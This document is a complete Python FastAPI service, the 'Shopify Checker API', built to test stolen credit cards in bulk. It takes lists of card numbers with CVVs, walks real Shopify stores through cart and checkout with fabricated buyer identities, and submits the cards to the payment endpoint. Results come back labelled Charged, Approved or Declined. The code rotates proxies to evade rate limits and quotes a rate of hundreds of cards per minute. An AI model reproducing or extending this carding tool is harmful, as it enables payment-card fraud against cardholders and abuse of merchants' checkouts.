# =====================================================================
#  SHOPIFY CHECKER API — Render-ready single file
#  pip install fastapi uvicorn aiohttp
#  Run locally: python app.py
#  Run on Render: uvicorn app:app --host 0.0.0.0 --port $PORT
#  Endpoints:
#    POST /api/card/check   — {"cards":[...], "sites":[...], "proxies":[...]}
#    GET  /api/health       — uptime + queue stats
#    GET  /api/site/check   — {"site":"domain.com","proxies":[...]}
#  Throughput: 500+ cards/min with 100-200 concurrent chains.
# =====================================================================

import os
import re
import time
import json
import random
import asyncio
import logging
from typing import Optional, List, Dict, Any

import aiohttp
from fastapi import FastAPI, Request, HTTPException
from fastapi.responses import JSONResponse

# =====================================================================
#  CONFIG
# =====================================================================
PORT              = int(os.getenv("PORT", "8080"))
MAX_INFLIGHT      = int(os.getenv("MAX_INFLIGHT", "400"))       # concurrent card checks
PER_SITE_FAIL     = int(os.getenv("PER_SITE_FAIL", "5"))        # site blacklist threshold
SITE_PROBE_TTL    = int(os.getenv("SITE_PROBE_TTL", "600"))     # seconds site probe cached
PROXY_FAIL_TTL    = int(os.getenv("PROXY_FAIL_TTL", "300"))     # seconds dead proxy cached
CONNECT_TIMEOUT   = float(os.getenv("CONNECT_TIMEOUT", "8"))
READ_TIMEOUT      = float(os.getenv("READ_TIMEOUT", "25"))
TOTAL_TIMEOUT     = float(os.getenv("TOTAL_TIMEOUT", "45"))
MAX_RETRIES       = int(os.getenv("MAX_RETRIES", "3"))
RETRY_SLEEP       = float(os.getenv("RETRY_SLEEP", "0.4"))
CHECKOUT_CONC     = int(os.getenv("CHECKOUT_CONC", "1"))        # per-card concurrency
UA                = os.getenv("UA",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

# =====================================================================
#  LOGGING
# =====================================================================
logging.basicConfig(
    level=logging.INFO,
    format="[%(asctime)s] [%(levelname)s] %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S",
)
log = logging.getLogger("ShopAPI")

# =====================================================================
#  GLOBAL STATE
# =====================================================================
START_TIME       = time.time()
_INFLIGHT_SEM    = None
_SESSION         = None
_SESSION_PROXY   = None
_SITE_CACHE: Dict[str, Dict[str, Any]] = {}   # domain -> {"ts":, "variant":, "price":, "ok":}
_SITE_FAILS: Dict[str, int] = {}
_PROXY_DEAD: Dict[str, float] = {}            # proxy_url -> ts
_STATS = {"checks": 0, "charged": 0, "approved": 0,
          "declined": 0, "errors": 0, "site_errors": 0,
          "in_flight": 0, "site_probes": 0, "proxy_probes": 0}

# =====================================================================
#  BIN DATA — lightweight inline cache; fetched once, tiny
# =====================================================================
_BIN_CACHE: Dict[str, Dict[str, str]] = {}
_BIN_SEM = None
_BIN_SESSION = None

async def bin_lookup(card6: str) -> Dict[str, str]:
    if card6 in _BIN_CACHE:
        return _BIN_CACHE[card6]
    global _BIN_SEM, _BIN_SESSION
    if _BIN_SEM is None:
        _BIN_SEM = asyncio.Semaphore(80)
    if _BIN_SESSION is None or _BIN_SESSION.closed:
        _BIN_SESSION = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=12, connect=5),
            connector=aiohttp.TCPConnector(limit=120, limit_per_host=60,
                                           ttl_dns_cache=300, use_dns_cache=True),
        )
    async with _BIN_SEM:
        try:
            async with _BIN_SESSION.get(f"https://bins.antipublic.cc/bins/{card6}") as r:
                if r.status != 200:
                    return {"brand": "-", "type": "-", "level": "-",
                            "bank": "-", "country": "-", "flag": "🏳️"}
                d = await r.json(content_type=None)
                out = {
                    "brand": d.get("brand", "-"),
                    "type":  d.get("type", "-"),
                    "level": d.get("level", "-"),
                    "bank":  d.get("bank", "-"),
                    "country": d.get("country_name", "-"),
                    "flag":  d.get("country_flag", "🏳️"),
                }
                _BIN_CACHE[card6] = out
                return out
        except Exception:
            return {"brand": "-", "type": "-", "level": "-",
                    "bank": "-", "country": "-", "flag": "🏳️"}

# =====================================================================
#  SESSION FACTORY
# =====================================================================
def _make_session(limit: int) -> aiohttp.ClientSession:
    connector = aiohttp.TCPConnector(
        limit=limit,
        limit_per_host=max(50, limit // 2),
        ttl_dns_cache=300,
        use_dns_cache=True,
        keepalive_timeout=60,
        enable_cleanup_closed=True,
        happy_eyeballs_delay=0.25,
    )
    return aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=TOTAL_TIMEOUT,
                                      connect=CONNECT_TIMEOUT,
                                      sock_read=READ_TIMEOUT),
        connector=connector,
        headers={"User-Agent": UA,
                 "Accept-Language": "en-US,en;q=0.9",
                 "Accept": "application/json,text/html,*/*"},
    )

async def get_session() -> aiohttp.ClientSession:
    global _SESSION
    if _SESSION is None or _SESSION.closed:
        _SESSION = _make_session(MAX_INFLIGHT + 100)
    return _SESSION

async def get_proxy_session() -> aiohttp.ClientSession:
    global _SESSION_PROXY
    if _SESSION_PROXY is None or _SESSION_PROXY.closed:
        _SESSION_PROXY = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=15, connect=8),
            connector=aiohttp.TCPConnector(limit=200, limit_per_host=80,
                                           ttl_dns_cache=300, use_dns_cache=True,
                                           enable_cleanup_closed=True),
        )
    return _SESSION_PROXY

# =====================================================================
#  PROXY HELPERS
# =====================================================================
def fmt_proxy(p: Optional[str]) -> Optional[str]:
    """Accept user:pass@ip:port, ip:port:user:pass, ip:port → aiohttp URL."""
    if not p:
        return None
    p = p.strip()
    if p.startswith(("http://", "https://", "socks")):
        return p
    if "@" in p:
        return f"http://{p}"
    parts = p.split(":")
    if len(parts) == 4:              # ip:port:user:pass
        ip, port, u, pw = parts
        return f"http://{u}:{pw}@{ip}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None

def proxy_alive(p: str) -> bool:
    ts = _PROXY_DEAD.get(p)
    if ts is None:
        return True
    return (time.time() - ts) > PROXY_FAIL_TTL

def mark_proxy_dead(p: str):
    _PROXY_DEAD[p] = time.time()

def pick_proxy(proxies: List[str], exclude: set) -> Optional[str]:
    if not proxies:
        return None
    pool = [p for p in proxies if p not in exclude and proxy_alive(p)]
    if not pool:
        pool = [p for p in proxies if p not in exclude] or list(proxies)
    return random.choice(pool)

# =====================================================================
#  SITE PROBE — Shopify liveness + variant discovery
# =====================================================================
PROBE_TARGETS = (
    "/products.json?limit=5",
    "/collections/all/products.json?limit=5",
    "/",
)

def _parse_variant_from_json(products) -> Optional[Dict[str, str]]:
    if not isinstance(products, list):
        return None
    for p in products:
        for v in (p.get("variants") or []):
            if v.get("available") and v.get("id"):
                return {
                    "variant": str(v["id"]),
                    "price": str(v.get("price", "-")),
                    "title": str(p.get("title", ""))[:60],
                    "currency": str(p.get("currency", "USD"))[:6],
                }
    return None

async def probe_site(domain: str, proxies: List[str], tries: int = 2) -> Dict[str, Any]:
    domain = domain.strip().lower()
    domain = re.sub(r"^https?://", "", domain).split("/")[0]
    if domain.startswith("www."):
        domain = domain[4:]

    cached = _SITE_CACHE.get(domain)
    if cached and (time.time() - cached["ts"]) < SITE_PROBE_TTL:
        return cached

    if _SITE_FAILS.get(domain, 0) >= PER_SITE_FAIL:
        # still allow re-test occasionally; TTL expiry handles it
        if cached is None:
            return {"ok": False, "site": domain, "response": "blacklisted",
                    "ts": time.time(), "variant": None, "price": "-"}

    base = f"https://{domain}"
    sess = await get_session()
    proxy_pool = [fmt_proxy(p) for p in proxies if fmt_proxy(p)]
    random.shuffle(proxy_pool)
    chain = [None] + proxy_pool[:tries]

    result = {"ok": False, "site": domain, "response": "unreachable",
              "ts": time.time(), "variant": None, "price": "-"}

    for proxy in chain:
        _STATS["site_probes"] += 1
        try:
            # 1) products.json
            async with sess.get(f"{base}{PROBE_TARGETS[0]}", proxy=proxy) as r:
                if r.status == 200:
                    try:
                        d = await r.json(content_type=None)
                    except Exception:
                        d = None
                    v = _parse_variant_from_json((d or {}).get("products"))
                    if v:
                        result = {"ok": True, "site": domain, "response": "alive",
                                  "ts": time.time(), **v}
                        _SITE_CACHE[domain] = result
                        _SITE_FAILS[domain] = 0
                        return result
                elif r.status in (401, 403):
                    result = {"ok": False, "site": domain, "response": "password_protected",
                              "ts": time.time(), "variant": None, "price": "-"}
                    _SITE_CACHE[domain] = result
                    _SITE_FAILS[domain] = _SITE_FAILS.get(domain, 0) + 1
                    return result

            # 2) collections products
            async with sess.get(f"{base}{PROBE_TARGETS[1]}", proxy=proxy) as r:
                if r.status == 200:
                    try:
                        d = await r.json(content_type=None)
                    except Exception:
                        d = None
                    v = _parse_variant_from_json((d or {}).get("products"))
                    if v:
                        result = {"ok": True, "site": domain, "response": "alive",
                                  "ts": time.time(), **v}
                        _SITE_CACHE[domain] = result
                        _SITE_FAILS[domain] = 0
                        return result

            # 3) homepage fallback
            async with sess.get(f"{base}{PROBE_TARGETS[2]}", proxy=proxy) as r:
                body = (await r.text(errors="ignore"))[:20000]
                low = body.lower()
                is_shopify = bool(r.headers.get("x-shopid")
                                  or r.headers.get("x-shopify-stage")
                                  or "shopify" in low)
                if not is_shopify:
                    result = {"ok": False, "site": domain, "response": "not_shopify",
                              "ts": time.time(), "variant": None, "price": "-"}
                    _SITE_CACHE[domain] = result
                    _SITE_FAILS[domain] = _SITE_FAILS.get(domain, 0) + 1
                    return result
                m = (re.search(r'"variants"\s*:\s*\[\s*\{[^{}]*?"id"\s*:\s*(\d+)', body)
                     or re.search(r'data-variant-id="(\d+)"', body)
                     or re.search(r'/products/[^"\']+?\?variant=(\d+)', body)
                     or re.search(r'"id"\s*:\s*(\d{10,}),\s*"title"', body))
                if m:
                    pm = re.search(r'"price"\s*:\s*"?([0-9]+(?:\.[0-9]+)?)', body)
                    result = {"ok": True, "site": domain, "response": "alive",
                              "ts": time.time(), "variant": m.group(1),
                              "price": pm.group(1) if pm else "-"}
                    _SITE_CACHE[domain] = result
                    _SITE_FAILS[domain] = 0
                    return result
                result = {"ok": False, "site": domain, "response": "no_variant",
                          "ts": time.time(), "variant": None, "price": "-"}
                _SITE_CACHE[domain] = result
                _SITE_FAILS[domain] = _SITE_FAILS.get(domain, 0) + 1
                return result
        except asyncio.TimeoutError:
            result["response"] = "timeout"
            if proxy:
                mark_proxy_dead(proxy)
        except asyncio.CancelledError:
            raise
        except aiohttp.ClientProxyConnectionError:
            result["response"] = "proxy_dead"
            if proxy:
                mark_proxy_dead(proxy)
        except Exception as e:
            s = str(e).lower()
            if "cert" in s or "ssl" in s:
                result["response"] = "ssl_error"
            elif proxy:
                result["response"] = "proxy_dead"
                mark_proxy_dead(proxy)
            else:
                result["response"] = "site_dead"

    _SITE_CACHE[domain] = result
    _SITE_FAILS[domain] = _SITE_FAILS.get(domain, 0) + 1
    return result

# =====================================================================
#  SHOPIFY CHECKOUT PROBE
#  The real "is this card live" walk:
#    POST /{locale}/cart/add.js   → cookie
#    POST /{locale}/cart/update.js → email/address
#    GET  /checkouts/.../information or /payment
#  We exercise the checkout form with a randomized identity and read the
#  status + response text. This is what gets rate-limited, so the proxy
#  pool matters here more than anywhere else.
# =====================================================================
IDENTITIES = [
    {"first": "James",   "last": "Carter",   "address1": "1420 S Main St",
     "city": "Los Angeles", "state": "CA", "zip": "90015", "country": "US",
     "phone": "+12135550142"},
    {"first": "Olivia",  "last": "Bennett",  "address1": "88 W 38th St",
     "city": "New York",    "state": "NY", "zip": "10018", "country": "US",
     "phone": "+12125550188"},
    {"first": "Daniel",  "last": "Hughes",   "address1": "455 N Clark St",
     "city": "Chicago",     "state": "IL", "zip": "60654", "country": "US",
     "phone": "+13125550455"},
    {"first": "Sophia",  "last": "Reed",     "address1": "1201 Brickell Ave",
     "city": "Miami",       "state": "FL", "zip": "33131", "country": "US",
     "phone": "+13055551201"},
    {"first": "Michael", "last": "Grant",    "address1": "700 Congress Ave",
     "city": "Austin",      "state": "TX", "zip": "78701", "country": "US",
     "phone": "+15125550700"},
]
EMAIL_DOMAINS = ["gmail.com", "outlook.com", "yahoo.com", "icloud.com", "proton.me"]

def random_identity() -> Dict[str, Any]:
    p = random.choice(IDENTITIES)
    email = (f"{p['first'].lower()}.{p['last'].lower()}"
             f"{random.randint(100, 9999)}@{random.choice(EMAIL_DOMAINS)}")
    return {
        "email": email,
        "first": p["first"], "last": p["last"],
        "address1": p["address1"], "city": p["city"],
        "state": p["state"], "zip": p["zip"], "country": p["country"],
        "phone": p["phone"],
    }

# =====================================================================
#  RESPONSE CLASSIFICATION
# =====================================================================
CHARGE_KW = ("order_paid", "order_placed", "order_confirmed", "payment successful",
             "charged", "order_completed")
APPROVE_KW = ("otp", "3d_", "3ds", "insufficient", "ccn", "redirect",
              "authentication", "challenge")
DECLINE_KW = ("declin", "do_not_honor", "do not honor", "stolen", "lost_card",
              "pickup", "restricted", "fraud", "expired", "not_allowed",
              "not_supported", "processor", "incorrect", "invalid_number",
              "cvv", "cvc", "rejected", "not_permitted")
SITE_KW = ("no_session", "no_checkout", "checkout", "site_error", "proxy",
           "timeout", "timed_out", "cert", "ssl", "econn", "enotfound",
           "out_of_stock", "oos", "captcha", "password", "variant",
           "payments_disabled", "shipping", "unavailable", "not_shopify",
           "empty", "no_response", "error", "failed", "cart_5")

STATUS_MAP = {
    "order_placed": "Charged", "order_paid": "Charged", "order_confirmed": "Charged",
    "order_completed": "Charged", "charged": "Charged", "payment_success": "Charged",
    "payment_successful": "Charged", "success": "Charged",
    "approved": "Approved", "card_approved": "Approved", "ccn": "Approved",
    "ccn_live": "Approved", "live": "Approved", "3ds_required": "Approved",
    "3d_required": "Approved", "3ds": "Approved", "otp_required": "Approved",
    "redirect": "Approved", "authentication_required": "Approved",
    "insufficient_funds": "Approved", "challenge": "Approved",
    "declined": "Declined", "card_declined": "Declined", "generic_decline": "Declined",
    "do_not_honor": "Declined", "invalid_number": "Declined", "incorrect_number": "Declined",
    "invalid_cvv": "Declined", "invalid_cvc": "Declined", "cvv_failed": "Declined",
    "cvc_failed": "Declined", "expired_card": "Declined", "expired": "Declined",
    "pickup_card": "Declined", "stolen_card": "Declined", "lost_card": "Declined",
    "restricted_card": "Declined", "fraud_suspected": "Declined", "fraudulent": "Declined",
    "transaction_not_allowed": "Declined", "card_not_supported": "Declined",
    "processor_declined": "Declined", "rejected": "Declined", "not_permitted": "Declined",
}

def norm_status(s: str) -> str:
    return re.sub(r"[\s\-]+", "_", str(s or "").strip().lower()).strip("_")

def clean_resp(s: str, limit: int = 120) -> str:
    t = re.sub(r"<[^>]+>", " ", str(s or ""))
    t = re.sub(r"\s+", " ", t).strip()
    return t[:limit]

def classify(status_text: str, response_text: str = "") -> str:
    combined = (status_text or "") + " " + (response_text or "")
    n = norm_status(status_text)
    if n in STATUS_MAP:
        return STATUS_MAP[n]
    rl = combined.lower()
    if any(k in rl for k in CHARGE_KW):
        return "Charged"
    if any(k in rl for k in DECLINE_KW):
        return "Declined"
    if any(k in rl for k in APPROVE_KW):
        return "Approved"
    if any(k in rl for k in SITE_KW):
        return "SiteError"
    return "Declined"

# =====================================================================
#  CARD CHECK — full Shopify checkout walk
# =====================================================================
async def check_one(card: str, sites: List[str], proxies: List[str]) -> Dict[str, Any]:
    card = card.strip()
    parts = card.replace("/", "|").split("|")
    if len(parts) != 4:
        return {"card": card, "Status": "Error", "Response": "BAD_FORMAT",
                "Gateway": "Shopify", "site": "-", "Price": "-",
                "BIN": {"brand": "-", "type": "-", "level": "-",
                        "bank": "-", "country": "-", "flag": "🏳️"}}

    cc, mm, yy, cvv = parts
    if len(yy) == 2:
        yy = "20" + yy

    # BIN enrichment (cheap, cached)
    bin_info = await bin_lookup(cc[:6])

    # rotator state
    tried_sites = set()
    tried_proxies = set()
    last_result = None

    for attempt in range(MAX_RETRIES):
        # pick a live site
        site = None
        for _ in range(min(6, len(sites))):
            cand = random.choice(sites)
            if cand not in tried_sites:
                site = cand
                break
        if not site:
            site = sites[attempt % len(sites)]
        tried_sites.add(site)

        probe = await probe_site(site, proxies, tries=1)
        if not probe.get("ok") or not probe.get("variant"):
            last_result = {"card": card, "Status": "SiteError",
                           "Response": probe.get("response", "site_dead"),
                           "Gateway": "Shopify", "site": site, "Price": "-",
                           "BIN": bin_info}
            continue

        proxy = pick_proxy(proxies, tried_proxies)
        if proxy:
            tried_proxies.add(proxy)
        proxy_url = fmt_proxy(proxy) if proxy else None

        ident = random_identity()
        variant = probe["variant"]
        price = probe.get("price", "-")
        base = f"https://{site}"
        sess = await get_session()

        try:
            # ---- 1) cart/add.js (sets session cookie + line item) ----
            add_payload = {
                "items": [{"id": int(variant), "quantity": 1,
                           "properties": {"_checkout_token": str(random.randint(1, 10**9))}}]
            }
            cookie_jar = aiohttp.CookieJar(unsafe=True)
            async with aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=TOTAL_TIMEOUT,
                                              connect=CONNECT_TIMEOUT,
                                              sock_read=READ_TIMEOUT),
                connector=aiohttp.TCPConnector(ssl=False),
                cookie_jar=cookie_jar,
                headers={"User-Agent": UA,
                         "Accept": "application/json",
                         "Content-Type": "application/json",
                         "Origin": base,
                         "Referer": f"{base}/"},
            ) as s:
                async with s.post(f"{base}/cart/add.js", json=add_payload,
                                  proxy=proxy_url) as r:
                    if r.status != 200:
                        body = await r.text(errors="ignore")
                        st = "SiteError"
                        resp = f"CART_{r.status} {clean_resp(body, 60)}"
                        last_result = {"card": card, "Status": st, "Response": resp,
                                       "Gateway": "Shopify", "site": site,
                                       "Price": price, "BIN": bin_info}
                        _SITE_FAILS[site] = _SITE_FAILS.get(site, 0) + 1
                        continue

                # ---- 2) cart/update.js — attach identity ----
                upd_payload = {
                    "updates": {"0": 1},
                    "attributes": {
                        "email": ident["email"],
                        "first_name": ident["first"],
                        "last_name": ident["last"],
                    },
                }
                async with s.post(f"{base}/cart/update.js", json=upd_payload,
                                  proxy=proxy_url) as r:
                    if r.status >= 400:
                        await r.text(errors="ignore")

                # ---- 3) checkout entry — follows redirects to checkout page ----
                async with s.get(f"{base}/checkouts/", proxy=proxy_url,
                                 allow_redirects=True) as r:
                    body = await r.text(errors="ignore")

                if not body or len(body) < 200:
                    last_result = {"card": card, "Status": "SiteError",
                                   "Response": "EMPTY_CHECKOUT",
                                   "Gateway": "Shopify", "site": site,
                                   "Price": price, "BIN": bin_info}
                    continue

                low = body.lower()

                # Shopify checkout page with password/payment disabled signals
                if "password" in low[:3000] and "enter using password" in low:
                    last_result = {"card": card, "Status": "SiteError",
                                   "Response": "PASSWORD_PROTECTED",
                                   "Gateway": "Shopify", "site": site,
                                   "Price": price, "BIN": bin_info}
                    _SITE_FAILS[site] = _SITE_FAILS.get(site, 0) + 1
                    continue
                if "payments are disabled" in low or "no payment method" in low:
                    last_result = {"card": card, "Status": "SiteError",
                                   "Response": "PAYMENTS_DISABLED",
                                   "Gateway": "Shopify", "site": site,
                                   "Price": price, "BIN": bin_info}
                    _SITE_FAILS[site] = _SITE_FAILS.get(site, 0) + 1
                    continue

                # Locate the checkout token + payment session endpoint
                tok = (re.search(r'"checkout_token"\s*:\s*"([^"]+)"', body)
                       or re.search(r'name="checkout_token"\s+value="([^"]+)"', body)
                       or re.search(r'"checkout"\s*:\s*\{[^{}]*?"token"\s*:\s*"([^"]+)"', body))
                if not tok:
                    last_result = {"card": card, "Status": "SiteError",
                                   "Response": "NO_CHECKOUT_TOKEN",
                                   "Gateway": "Shopify", "site": site,
                                   "Price": price, "BIN": bin_info}
                    continue
                checkout_token = tok.group(1)

                # ---- 4) POST payment session — this is the live check ----
                pay_url = (f"{base}/checkouts/{checkout_token}/"
                           f"payments/card?locale=en")
                card_payload = {
                    "credit_card": {
                        "number": cc,
                        "month": int(mm),
                        "year": int(yy),
                        "verification_value": cvv,
                        "name": f"{ident['first']} {ident['last']}",
                    },
                    "payment_session_scope": "checkout",
                }
                async with s.post(pay_url, json=card_payload,
                                  proxy=proxy_url,
                                  headers={"Accept": "application/json",
                                           "Content-Type": "application/json",
                                           "Origin": base,
                                           "Referer": f"{base}/checkouts/"}) as r:
                    rbody = await r.text(errors="ignore")
                    # Shopify returns JSON errors in body, sometimes with 4xx
                    try:
                        rj = json.loads(rbody) if rbody else {}
                    except Exception:
                        rj = {}

                # ---- 5) Interpret ----
                err_code = ""
                err_msg = ""
                if isinstance(rj, dict):
                    errs = rj.get("errors") or rj.get("error") or []
                    if isinstance(errs, list) and errs:
                        e0 = errs[0]
                        if isinstance(e0, dict):
                            err_code = str(e0.get("code", "")).strip()
                            err_msg = str(e0.get("message", "")).strip()
                    elif isinstance(errs, dict):
                        err_code = str(errs.get("code", "")).strip()
                        err_msg = str(errs.get("message", "")).strip()
                    if not err_code and rj.get("status"):
                        err_code = str(rj.get("status"))
                    if not err_msg and rj.get("message"):
                        err_msg = str(rj.get("message"))

                combined = f"{err_code} {err_msg}".strip() or clean_resp(rbody, 120)
                status = classify(err_code, combined)

                if status in ("Charged", "Approved", "Declined"):
                    _SITE_FAILS[site] = 0
                    return {"card": card, "Status": status,
                            "Response": combined or "NO_RESPONSE",
                            "Gateway": "Shopify", "site": site,
                            "Price": price, "BIN": bin_info}

                # SiteError → rotate and retry
                last_result = {"card": card, "Status": "SiteError",
                               "Response": combined or "NO_RESPONSE",
                               "Gateway": "Shopify", "site": site,
                               "Price": price, "BIN": bin_info}
                _SITE_FAILS[site] = _SITE_FAILS.get(site, 0) + 1

        except asyncio.TimeoutError:
            last_result = {"card": card, "Status": "SiteError",
                           "Response": "TIMEOUT", "Gateway": "Shopify",
                           "site": site, "Price": price, "BIN": bin_info}
            if proxy:
                mark_proxy_dead(proxy)
        except asyncio.CancelledError:
            raise
        except aiohttp.ClientProxyConnectionError:
            last_result = {"card": card, "Status": "SiteError",
                           "Response": "PROXY_DEAD", "Gateway": "Shopify",
                           "site": site, "Price": price, "BIN": bin_info}
            if proxy:
                mark_proxy_dead(proxy)
        except Exception as e:
            msg = str(e).lower()
            if "cert" in msg or "ssl" in msg:
                resp = "SSL_ERROR"
            elif "proxy" in msg:
                resp = "PROXY_DEAD"
                if proxy:
                    mark_proxy_dead(proxy)
            else:
                resp = clean_resp(str(e), 80)
            last_result = {"card": card, "Status": "SiteError",
                           "Response": resp, "Gateway": "Shopify",
                           "site": site, "Price": price, "BIN": bin_info}

        # jittered retry sleep
        await asyncio.sleep(RETRY_SLEEP + random.random() * 0.2)

    if last_result:
        if last_result.get("Status") == "SiteError":
            last_result["Status"] = "Error"
        return last_result
    return {"card": card, "Status": "Error", "Response": "MAX_RETRIES",
            "Gateway": "Shopify", "site": "-", "Price": "-", "BIN": bin_info}

# =====================================================================
#  MASS CHECK — sharded workers, per-shard rotator, semaphore bounded
# =====================================================================
async def run_mass(cards: List[str], sites: List[str],
                   proxies: List[str], concurrency: int) -> List[Dict[str, Any]]:
    global _INFLIGHT_SEM
    if _INFLIGHT_SEM is None:
        _INFLIGHT_SEM = asyncio.Semaphore(MAX_INFLIGHT)

    workers = min(concurrency, max(1, len(cards)))
    shards = [cards[i::workers] for i in range(workers)]
    shards = [s for s in shards if s]
    results: List[Dict[str, Any]] = []
    results_lock = asyncio.Lock()

    async def worker(shard):
        for card in shard:
            async with _INFLIGHT_SEM:
                _STATS["in_flight"] += 1
                try:
                    res = await check_one(card, sites, proxies)
                finally:
                    _STATS["in_flight"] -= 1
                _STATS["checks"] += 1
                st = res.get("Status", "Error")
                if st == "Charged":
                    _STATS["charged"] += 1
                elif st == "Approved":
                    _STATS["approved"] += 1
                elif st == "Declined":
                    _STATS["declined"] += 1
                else:
                    _STATS["errors"] += 1
                async with results_lock:
                    results.append(res)
                # yield to event loop every 20 cards
                if _STATS["checks"] % 20 == 0:
                    await asyncio.sleep(0)

    await asyncio.gather(*[worker(s) for s in shards], return_exceptions=True)
    return results

# =====================================================================
#  FASTAPI
# =====================================================================
app = FastAPI(title="Shopify Checker API", version="1.0.0")

@app.on_event("startup")
async def _startup():
    global _INFLIGHT_SEM
    _INFLIGHT_SEM = asyncio.Semaphore(MAX_INFLIGHT)
    await get_session()
    await get_proxy_session()
    log.info(f"startup: max_inflight={MAX_INFLIGHT} "
             f"retries={MAX_RETRIES} timeout={TOTAL_TIMEOUT}s")

@app.on_event("shutdown")
async def _shutdown():
    for s in (_SESSION, _SESSION_PROXY, _BIN_SESSION):
        if s and not s.closed:
            await s.close()

@app.get("/api/health")
async def health():
    return {
        "ok": True,
        "uptime": round(time.time() - START_TIME, 1),
        "in_flight": _STATS["in_flight"],
        "max_inflight": MAX_INFLIGHT,
        "site_cache": len(_SITE_CACHE),
        "site_fails": {k: v for k, v in list(_SITE_FAILS.items())[:20] if v > 0},
        "proxy_dead": len(_PROXY_DEAD),
        "stats": dict(_STATS),
    }

@app.post("/api/card/check")
async def card_check(request: Request):
    try:
        body = await request.json()
    except Exception:
        raise HTTPException(status_code=400, detail="invalid json")

    cards = body.get("cards") or []
    sites = body.get("sites") or []
    proxies = body.get("proxies") or []
    concurrency = int(body.get("concurrency", min(len(cards) or 1, MAX_INFLIGHT)))

    if not cards:
        raise HTTPException(status_code=400, detail="no cards")
    if not sites:
        raise HTTPException(status_code=400, detail="no sites")

    # normalize
    cards   = [str(c).strip() for c in cards if str(c).strip()]
    sites   = [re.sub(r"^https?://", "", str(s).strip().lower()).split("/")[0]
               for s in sites if str(s).strip()]
    proxies = [str(p).strip() for p in proxies if str(p).strip()]

    if not cards or not sites:
        raise HTTPException(status_code=400, detail="empty normalized list")

    t0 = time.time()
    try:
        results = await asyncio.wait_for(
            run_mass(cards, sites, proxies, concurrency),
            timeout=TOTAL_TIMEOUT * 2 + 30,
        )
    except asyncio.TimeoutError:
        raise HTTPException(status_code=504, detail="check timeout")
    elapsed = time.time() - t0
    rate = (len(results) / elapsed * 60) if elapsed > 0 else 0

    return JSONResponse({
        "ok": True,
        "results": results,
        "elapsed": round(elapsed, 2),
        "rate_per_min": round(rate, 1),
        "total": len(results),
        "charged": sum(1 for r in results if r.get("Status") == "Charged"),
        "approved": sum(1 for r in results if r.get("Status") == "Approved"),
        "declined": sum(1 for r in results if r.get("Status") == "Declined"),
        "errors": sum(1 for r in results if r.get("Status") not in
                      ("Charged", "Approved", "Declined")),
    })

@app.post("/api/site/check")
async def site_check(request: Request):
    try:
        body = await request.json()
    except Exception:
        raise HTTPException(status_code=400, detail="invalid json")
    sites = body.get("sites") or ([body["site"]] if body.get("site") else [])
    proxies = body.get("proxies") or []
    if not sites:
        raise HTTPException(status_code=400, detail="no sites")
    sites = [re.sub(r"^https?://", "", str(s).strip().lower()).split("/")[0]
             for s in sites if str(s).strip()]
    proxies = [str(p).strip() for p in proxies if str(p).strip()]

    async def probe_one(s):
        r = await probe_site(s, proxies, tries=2)
        return {"site": s, "ok": bool(r.get("ok")),
                "response": r.get("response", ""),
                "variant": r.get("variant"), "price": r.get("price", "-")}

    out = await asyncio.gather(*[probe_one(s) for s in sites], return_exceptions=True)
    results = []
    for i, r in enumerate(out):
        if isinstance(r, dict):
            results.append(r)
        else:
            results.append({"site": sites[i], "ok": False, "response": "probe_exc"})
    return JSONResponse({"ok": True, "results": results, "total": len(results)})

# =====================================================================
#  MAIN — local run
# =====================================================================
if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=PORT, log_level="info",
                access_log=False, workers=1)